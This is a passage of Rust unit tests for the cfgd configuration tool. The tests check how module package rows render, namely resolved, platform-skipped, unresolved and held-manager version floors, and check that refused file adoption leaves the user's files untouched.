    unsatisfiable.min_version = Some("1.0".to_string());
    // Gated ON for the fixture's own platform AND unsatisfiable, which is the
    // only shape that can carry the gate twice: `declared_package_clauses`
    // puts it inside the parenthetical, and the row used to append it again.
    let mut gated_unsatisfiable = make_pkg("gated-tool");
    gated_unsatisfiable.platforms = vec!["linux".to_string()];
    gated_unsatisfiable.prefer = vec!["nix".to_string()];

    let spec = cfgd_core::config::ModuleSpec {
        packages: vec![
            make_pkg("ripgrep"),
            gated,
            unsatisfiable,
            gated_unsatisfiable,
        ],
        ..Default::default()
    };

    let (printer, _cap) = cfgd_core::output::Printer::for_test_doc();
    let state = cfgd_core::state::StateStore::open_in_memory().unwrap();
    let cx = cfgd_core::providers::PackageContext::new(&printer, &state);
    let rows = super::list_show::module_show_resolved_rows(
        &spec,
        "dev-tools",
        &platform,
        &mgr_map,
        Some(&cx),
    );

    assert_eq!(rows.len(), 4, "one row per declared package: {rows:#?}");
    match &rows[0] {
        super::list_show::PackageDisplay::Resolved {
            name,
            manager,
            resolved_name,
            version,
        } => {
            assert_eq!(name, "ripgrep");
            assert_eq!(manager, "apt", "the one available manager holding it wins");
            assert_eq!(resolved_name, "ripgrep");
            assert_eq!(
                version.as_deref(),
                Some("14.1.0"),
                "the row states what the manager OFFERS, which is what \
                 `fill_available_versions` fills, whatever the installed copy is"
            );
        }
        other => panic!("a package an available manager holds resolves: {other:#?}"),
    }
    match &rows[1] {
        super::list_show::PackageDisplay::Skipped { name, platforms } => {
            assert_eq!(name, "mas-cli");
            assert_eq!(
                platforms, ", platforms: darwin",
                "the row says which host the entry was declared for"
            );
        }
        other => panic!("a platform-gated entry resolves to nothing on this host: {other:#?}"),
    }
    match &rows[2] {
        super::list_show::PackageDisplay::Unresolved { summary, error } => {
            assert_eq!(
                summary, "obscure-tool (prefer: nix; min: 1.0)",
                "every declared clause sits inside the ONE parenthetical, \
                 separated as clauses"
            );
            assert!(!error.is_empty(), "the row states why it could not resolve");
            // A page showing this row was typed by hand once and went on
            // promising `(prefer: nix), min: 1.0` for the two releases after
            // the composer stopped producing it. Both copies are read here, so
            // a shape change fails beside the code that made it.
            let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
            let shipped = [
                root.join("tests/output_snapshots/module_show/resolved.txt"),
                root.join("../../docs/cli-reference.md"),
            ];
            for path in shipped {
                let body = cfgd_core::test_helpers::walked_file_body(&path);
                assert!(
                    body.contains(summary.as_str()),
                    "{} shows a `module show --resolved` row the composer does \
                     not produce; it must read {summary:?}",
                    path.display()
                );
                // Containment alone passes a page holding the right bytes in
                // one block and the spelling the composer stopped producing in
                // another, which is the state both pages were actually in.
                assert!(
                    !body.contains("(prefer: nix), min"),
                    "{} still shows the comma-separated spelling no composer \
                     produces",
                    path.display()
                );
            }
        }
        other => panic!("an entry no available manager can satisfy is unresolved: {other:#?}"),
    }
    match &rows[3] {
        super::list_show::PackageDisplay::Unresolved { summary, .. } => {
            assert_eq!(
                summary, "gated-tool (platforms: linux; prefer: nix)",
                "the gate is one of the declared clauses, so the row names it \
                 once"
            );
            assert_eq!(
                summary.matches("platforms:").count(),
                1,
                "an unresolved row states its platform gate exactly once: \
                 {summary:?}"
            );
        }
        other => {
            panic!("an entry gated ON for this host but unsatisfiable is unresolved: {other:#?}")
        }
    }
}

/// A declared package that NAMES a manager this host already holds renders the
/// one composer's sentence, and the row's `met` flag carries the judgment.
///
/// The rows a reader sees for the two answers differ only in that flag and in
/// the clause, and both come from `HeldManager::clause`. Built by hand once,
/// the row promised a shortfall the resolution never made: the clause is
/// asserted here as the composer produces it, over the real resolution.
#[test]
fn module_show_resolved_rows_state_a_held_managers_floor_judgment() {
    use cfgd_core::providers::PackageManager;
    use cfgd_core::test_helpers::MockPackageManager;

    let cargo = MockPackageManager::new("cargo")
        .offering("cargo", "1.75")
        .reporting_version("1.80");
    let npm = MockPackageManager::new("npm").offering("npm", "9.0.0");
    let mgr_map: std::collections::HashMap<String, &dyn PackageManager> = [
        ("cargo".to_string(), &cargo as &dyn PackageManager),
        ("npm".to_string(), &npm as &dyn PackageManager),
    ]
    .into_iter()
    .collect();
    let platform = cfgd_core::platform::Platform {
        os: cfgd_core::platform::Os::Linux,
        distro: cfgd_core::platform::Distro::Debian,
        version: "12".to_string(),
        arch: cfgd_core::platform::Arch::X86_64,
    };

    let mut held_short = make_pkg("cargo");
    held_short.min_version = Some("1.85".to_string());
    held_short.prefer = vec!["cargo".to_string()];
    // The manager states no version at all, which is neither a pass nor a
    // shortfall: the row carries the unproven clause and fails the flag.
    let mut held_unproven = make_pkg("npm");
    held_unproven.min_version = Some("10.0".to_string());
    held_unproven.prefer = vec!["npm".to_string()];

    let spec = cfgd_core::config::ModuleSpec {
        packages: vec![held_short, held_unproven],
        ..Default::default()
    };

    let (printer, _cap) = cfgd_core::output::Printer::for_test_doc();
    let state = cfgd_core::state::StateStore::open_in_memory().unwrap();
    let cx = cfgd_core::providers::PackageContext::new(&printer, &state);
    let rows = super::list_show::module_show_resolved_rows(
        &spec,
        "dev-tools",
        &platform,
        &mgr_map,
        Some(&cx),
    );

    let expected_short = cfgd_core::modules::HeldManager {
        aliases: Vec::new(),
        package: "cargo".into(),
        module: "dev-tools".into(),
        floor: "1.85".into(),
        judgment: cfgd_core::modules::FloorJudgment::Short {
            version: "1.80".into(),
        },
    }
    .clause(Some(&cargo));
    match &rows[0] {
        super::list_show::PackageDisplay::Held {
            name,
            clause,
            met,
            version,
            min_version,
        } => {
            assert_eq!(name, "cargo");
            assert_eq!(clause, &expected_short);
            assert!(!met, "a floor this host falls short of is not met");
            assert_eq!(
                version.as_deref(),
                Some("1.80"),
                "the operand the verdict was measured against rides as a field"
            );
            assert_eq!(
                min_version, "1.85",
                "and so does the floor it was measured against"
            );
        }
        other => panic!("an entry naming a held manager renders its judgment: {other:#?}"),
    }
    match &rows[1] {
        super::list_show::PackageDisplay::Held {
            name,
            clause,
            met,
            version,
            min_version,
        } => {
            assert_eq!(name, "npm");
            assert_eq!(
                version.as_deref(),
                None,
                "a floor nothing could judge names no version"
            );
            assert_eq!(min_version, "10.0");
            let unproven = cfgd_core::modules::HeldManager {
                aliases: Vec::new(),
                package: "npm".into(),
                module: "dev-tools".into(),
                floor: "10.0".into(),
                judgment: cfgd_core::modules::judge_declared_floor(&npm, "npm", "10.0", None),
            }
            .clause(Some(&npm));
            assert_eq!(clause, &unproven);
            assert!(!met, "a floor nothing could judge is not met");
        }
        other => panic!("a floor nothing could judge is still a held row: {other:#?}"),
    }

    let wire = serde_json::to_value(&rows).expect("the rows serialize");
    assert_eq!(wire[0]["state"], "held");
    assert_eq!(
        (&wire[0]["version"], &wire[0]["minVersion"]),
        (&serde_json::json!("1.80"), &serde_json::json!("1.85")),
        "a consumer reads both operands as fields, camelCase like every other key"
    );
    assert!(
        wire[1]["version"].is_null() && wire[1]["minVersion"] == "10.0",
        "a floor nothing could judge states the floor and a null version: {}",
        wire[1]
    );
}

// ─── `--file` adoption never replaces a file ───────────────────

#[test]
fn a_module_file_whose_place_is_taken_is_refused_before_any_file_moves() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "mod1",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mod1\nspec:\n  packages: []\n",
    );
    let taken = dir.path().join("modules/mod1/files/app.conf");
    std::fs::create_dir_all(taken.parent().unwrap()).unwrap();
    std::fs::write(&taken, "kept").unwrap();
    let home = tempfile::tempdir().unwrap();
    // The first file has a free place, so a check made file by file would have
    // moved it by the time the second is refused.
    let first = home.path().join("free.conf");
    let second = home.path().join("app.conf");
    std::fs::write(&first, "first").unwrap();
    std::fs::write(&second, "second").unwrap();

    let args = super::ModuleUpdateArgs {
        files: vec![first.display().to_string(), second.display().to_string()],
        ..make_module_update_args("mod1")
    };
    let err = cmd_module_update_local(&test_cli(dir.path()), &make_printer(), &args).unwrap_err();
    assert!(err.to_string().contains("app.conf"), "{err}");
    for (path, body) in [(&first, "first"), (&second, "second")] {
        assert!(!path.is_symlink(), "{} was replaced", path.display());
        assert_eq!(std::fs::read_to_string(path).unwrap(), body);
    }
    assert_eq!(std::fs::read_to_string(&taken).unwrap(), "kept");
}

#[test]
fn module_create_refused_for_another_flag_leaves_the_file_where_it_was() {
    let dir = setup_config_dir();
    let home = tempfile::tempdir().unwrap();
    let source = home.path().join("app.conf");
    std::fs::write(&source, "mine").unwrap();
    let args = super::ModuleCreateArgs {
        files: vec![source.display().to_string()],
        env: vec!["no-value-given".to_string()],
        ..make_module_create_args("fresh")
    };
    crate::cli::RunContext::for_test(&test_cli(dir.path()), &make_printer(), |run| {
        cmd_module_create(run, &args)
    })
    .unwrap_err();
    assert!(!source.is_symlink());
    assert_eq!(std::fs::read_to_string(&source).unwrap(), "mine");
}
